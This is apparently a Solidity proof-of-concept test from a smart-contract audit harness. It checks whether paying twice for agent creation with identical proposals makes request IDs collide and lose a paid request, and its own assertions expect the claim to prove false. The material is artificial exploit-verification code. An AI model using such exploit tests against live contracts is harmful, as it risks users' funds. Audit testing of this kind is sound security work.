// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L01_r2 is ExhibitHarness {
    address victim = makeAddr("victim");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        _victim(victim);
        _protocol(feeWallet);
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        // Same user, same block, identical base64Proposal, two projectIds
        // (re-using the SAME projectId is impossible: setProjectId reverts with
        // "projectId already exists", so this is the closest reachable variant
        // of the claimed duplicate-request scenario).
        bytes32 pid1 = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        bytes32 pid2 = bytes32(0x1111111111111111111111111111111111111111111111111111111111111111);
        string memory prop = "proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        vm.startPrank(victim);
        bytes32 rid1 = blueprint.createAgentWithToken(pid1, prop, address(0), url1, address(mockToken));
        bytes32 rid2 = blueprint.createAgentWithToken(pid2, prop, address(0), url2, address(mockToken));
        vm.stopPrank();

        // victim paid twice
        assertEq(mockToken.balanceOf(feeWallet), 200e18, "victim did not pay twice");

        // Claimed harm: hardcoded index 0 makes the two requestIDs collide so
        // one paid request is overwritten/lost.
        assertTrue(rid1 == rid2, "requestIDs distinct - no overwrite, claim false");

        // If they somehow collided, only one request could be finalized.
        vm.prank(workerAddress);
        (bool okPick1,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, rid1)
        );
        vm.prank(workerAddress);
        (bool okPick2,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, rid2)
        );
        assertTrue(!(okPick1 && okPick2), "both requests usable - no lost request, claim false");
    }
}
